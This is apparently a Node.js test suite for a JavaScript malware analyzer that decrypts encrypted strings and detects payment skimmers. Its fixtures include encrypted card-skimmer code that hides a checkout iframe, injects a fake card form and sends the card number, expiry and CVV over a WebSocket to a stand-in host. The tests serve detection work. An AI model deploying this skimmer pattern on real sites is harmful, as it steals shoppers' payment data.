import test from 'node:test';
import assert from 'node:assert/strict';
import { createCipheriv, pbkdf2Sync } from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { analyze, decryptEmbeddedStrings } from '../src/index.js';
import { unescapeStored } from '../src/unwrap.js';

function encrypted(text, password) {
  const salt = Buffer.alloc(16, 1), iv = Buffer.alloc(12, 2);
  const key = pbkdf2Sync(password, salt, 100000, 32, 'sha256');
  const cipher = createCipheriv('aes-256-gcm', key, iv);
  return Buffer.concat([salt, iv, cipher.update(text), cipher.final(), cipher.getAuthTag()]).toString('base64');
}

function skimmerSource(password = 'test-key') {
  const form = `<input autocomplete="cc-number"><input autocomplete="cc-exp"><input autocomplete="cc-csc"><script>parent.postMessage({number:n.value,exp:e.value,cvv:c.value},'*')</script>`;
  const payload = encrypted(form, password);
  return `const cfg={secret:'${password}',form:'${payload}'};
    async function key() { const p={name:'PBKDF2',iterations:100000,hash:'SHA-256'}, c={name:'AES-GCM'};
      await crypto.subtle.importKey('raw', encoder.encode(cfg.secret), p, false, ['deriveKey']); }
    const socket=new WebSocket('wss://example.test/ws');
    const original=document.querySelector('iframe'), replacement=document.createElement('iframe');
    original.style.display='none'; replacement.srcdoc=await decrypt(cfg.form); original.after(replacement);
    window.addEventListener('message',e=>socket.send(JSON.stringify(e.data)));`;
}

function encryptedSocketSource(host = 'control.example.test') {
  const endpoint = encrypted(host, 'test-key');
  return `const config={secret:'test-key', endpoint:'${endpoint}'};
    const helpers={ decode: async function(value) {
      const p={name:'PBKDF2',iterations:100000,hash:'SHA-256'}, c={name:'AES-GCM'};
      const bytes=atob(value);
      await crypto.subtle.importKey('raw', encoder.encode(config.secret), p, false, ['deriveKey']);
      return crypto.subtle.decrypt(c, key, bytes);
    }};
    const socket=new WebSocket('wss://'+await helpers.decode(config.endpoint)+'/ws');`;
}

test('recovers authenticated embedded strings without running the input', async () => {
  const secret = 'test-key';
  const payload = encrypted('sensitive configuration', secret);
  const invalid = encrypted('other configuration', 'wrong-key');
  const source = `const config = { secret: '${secret}', payload: '${payload}', invalid: '${invalid}' };
    globalThis.__decryptFixtureRan = true;
    async function read(x) {
      const p = {name: 'PBKDF2', iterations: 100000, hash: 'SHA-256'};
      const c = {name: 'AES-GCM', length: 256};
      await crypto.subtle.importKey('raw', encoder.encode(config.secret), p, false, ['deriveKey']);
    }`;
  const values = await decryptEmbeddedStrings(source);
  assert.deepEqual(values.map(({ property, text }) => ({ property, text })), [{ property: 'payload', text: 'sensitive configuration' }]);
  assert.equal(globalThis.__decryptFixtureRan, undefined);
  assert.deepEqual(await decryptEmbeddedStrings(`const x = '${payload}';`), []);
  const cli = spawnSync(process.execPath, [new URL('../bin/jsdecoder.js', import.meta.url).pathname, 'decrypt', '-', '--json'], { input: source, encoding: 'utf8' });
  assert.equal(cli.status, 0, cli.stderr);
  assert.equal(JSON.parse(cli.stdout)[0].text, 'sensitive configuration');
});

test('analysis recovers encrypted payment form and identifies the replacement and network behavior', async () => {
  const form = `<input autocomplete="cc-number"><input autocomplete="cc-exp"><input autocomplete="cc-csc"><script>parent.postMessage({number: n.value, exp: e.value, cvv: c.value}, '*')</script>`;
  const payload = encrypted(form, 'test-key');
  const source = `const cfg={secret:'test-key', form:'${payload}'};
    async function key() { const p={name:'PBKDF2',iterations:100000,hash:'SHA-256'}, c={name:'AES-GCM'};
      await crypto.subtle.importKey('raw', encoder.encode(cfg.secret), p, false, ['deriveKey']); }
    const socket = new WebSocket('wss://example.test/ws');
    const original = document.querySelector('iframe'); const replacement = document.createElement('iframe');
    original.style.display = 'none'; replacement.srcdoc = await decrypt(cfg.form); original.after(replacement);
    window.addEventListener('message', e => socket.send(JSON.stringify(e.data)));`;
  const report = await analyze(source);
  assert.equal(report.risk, 'critical');
  assert.ok(report.findings.some((finding) => finding.id === 'payment-form-skimmer'));
  assert.ok(report.decryptedStrings.some((item) => item.text === form));
  const cli = spawnSync(process.execPath, [new URL('../bin/jsdecoder.js', import.meta.url).pathname, 'analyze', '-', '--json'], { input: source, encoding: 'utf8' });
  assert.equal(cli.status, 0, cli.stderr);
  assert.equal(JSON.parse(cli.stdout).risk, 'critical');
  const benign = await analyze(source.replace("original.style.display = 'none'", "original.style.display = 'block'"));
  assert.ok(!benign.findings.some((finding) => finding.id === 'payment-form-skimmer'));
});

test('decrypts multiple HTML scripts independently and maps each finding to its original location', async () => {
  const first = skimmerSource('key-one'), second = skimmerSource('key-two');
  const html = `<html>\n<script>${first}</script>\n<script>${second}</script></html>`;
  const report = await analyze(html);
  assert.equal(report.risk, 'critical');
  assert.equal(report.decryptedStrings.length, 2);
  const findings = report.findings.find((item) => item.id === 'payment-form-skimmer').evidence.occurrences;
  assert.equal(findings.length, 2);
  for (const [index, occurrence] of findings.entries()) {
    assert.equal(occurrence.line, html.slice(0, occurrence.start).split('\n').length);
    assert.equal(html.slice(occurrence.start, occurrence.end).replace(/\s+/g, ' ').slice(0, 160), occurrence.snippet);
    assert.equal(report.decryptedStrings[index].start, occurrence.start);
    assert.equal(report.decryptedStrings[index].end, occurrence.end);
  }
});

test('maps encrypted findings through serialized and repeatedly escaped stored text', async () => {
  const code = skimmerSource();
  const escape = (s) => s.replace(/[\\"'\r\n\0]/g, (c) => ({ '\\': '\\\\', '"': '\\"', "'": "\\'", '\r': '\\r', '\n': '\\n', '\0': '\\0' })[c]);
  const page = `<script>\n${code}\n</script>`;
  const stored = escape(escape(`s:${Buffer.byteLength(page)}:"${page}";`));
  const report = await analyze(stored);
  assert.equal(report.input.unwrapped.rounds, 2);
  assert.equal(report.risk, 'critical');
  const occurrence = report.findings.find((item) => item.id === 'payment-form-skimmer').evidence.occurrences[0];
  assert.equal(occurrence.line, 1);
  assert.equal(occurrence.column, occurrence.start);
  assert.equal(report.decryptedStrings[0].start, occurrence.start);
  assert.match(stored.slice(occurrence.start, occurrence.end), /^[\\]+\x27/);
  const excerpt = stored.slice(occurrence.start, occurrence.end);
  assert.equal(unescapeStored(unescapeStored(excerpt).text).text.replace(/\s+/g, ' ').slice(0, 160), occurrence.snippet);
});

test('decrypts an escaped stored JavaScript fragment without markup', async () => {
  const code = skimmerSource();
  const stored = code.replace(/[\\"'\n]/g, (c) => ({ '\\': '\\\\', '"': '\\"', "'": "\\'", '\n': '\\n' })[c]);
  const report = await analyze(stored);
  assert.equal(report.input.kind, 'javascript');
  assert.equal(report.input.unwrapped.rounds, 1);
  assert.equal(report.risk, 'critical');
  const occurrence = report.findings.find((item) => item.id === 'payment-form-skimmer').evidence.occurrences[0];
  assert.equal(unescapeStored(stored.slice(occurrence.start, occurrence.end)).text.slice(0, 160), occurrence.snippet);
});

test('decrypts valid scripts even if another script is malformed, without combining unrelated scripts', async () => {
  const code = skimmerSource();
  const report = await analyze(`<script>let broken = ;</script><script>${code}</script>`);
  assert.equal(report.metadata.parsed, false);
  assert.equal(report.risk, 'critical');
  const split = code.replace("original.style.display='none';", '');
  const unrelated = await analyze(`<script>${split}</script><script>const x={style:{}}; x.style.display='none';</script>`);
  assert.equal(unrelated.decryptedStrings.length, 1);
  assert.ok(!unrelated.findings.some((finding) => finding.id === 'payment-form-skimmer'));
});

test('reconstructs a WebSocket URL from its authenticated encrypted host in JavaScript, HTML and stored text', async () => {
  const code = encryptedSocketSource(), expected = 'wss://control.example.test/ws';
  const html = `<script>${code}</script>`;
  const escape = (s) => s.replace(/[\\"'\n]/g, (c) => ({ '\\': '\\\\', '"': '\\"', "'": "\\'", '\n': '\\n' })[c]);
  for (const source of [code, html, escape(escape(html))]) {
    const report = await analyze(source);
    assert.ok(report.indicators.urls.includes(expected));
    assert.ok(report.indicators.websocketUrls.includes(expected));
    assert.ok(report.indicators.domains.includes('control.example.test'));
  }
});

test('does not invent WebSocket URLs from unrelated functions, changed properties or unknown URL pieces', async () => {
  const code = encryptedSocketSource();
  const negatives = [
    code.replace('helpers.decode(config.endpoint)', 'other(config.endpoint)'),
    code.replace('return crypto.subtle.decrypt(c, key, bytes);', "await crypto.subtle.decrypt(c, key, bytes); return 'unrelated.example';"),
    code.replace('helpers.decode(config.endpoint)', 'helpers.decode(config.other)'),
    code.replace("+'/ws'", "+unknownPath"),
    code.replace('const socket=new', "config.endpoint='changed'; const socket=new"),
    code.replace('const socket=new', 'helpers.decode=other; const socket=new'),
    code.replace('const socket=new', 'async function unrelated(config) { return new WebSocket(\'wss://\'+await helpers.decode(config.endpoint)+\'/ws\'); } const socket=new').replace("const socket=new WebSocket('wss://'+await helpers.decode(config.endpoint)+'/ws');", ''),
  ];
  for (const source of negatives) {
    const report = await analyze(source);
    assert.deepEqual(report.indicators.websocketUrls, [], source);
  }
});
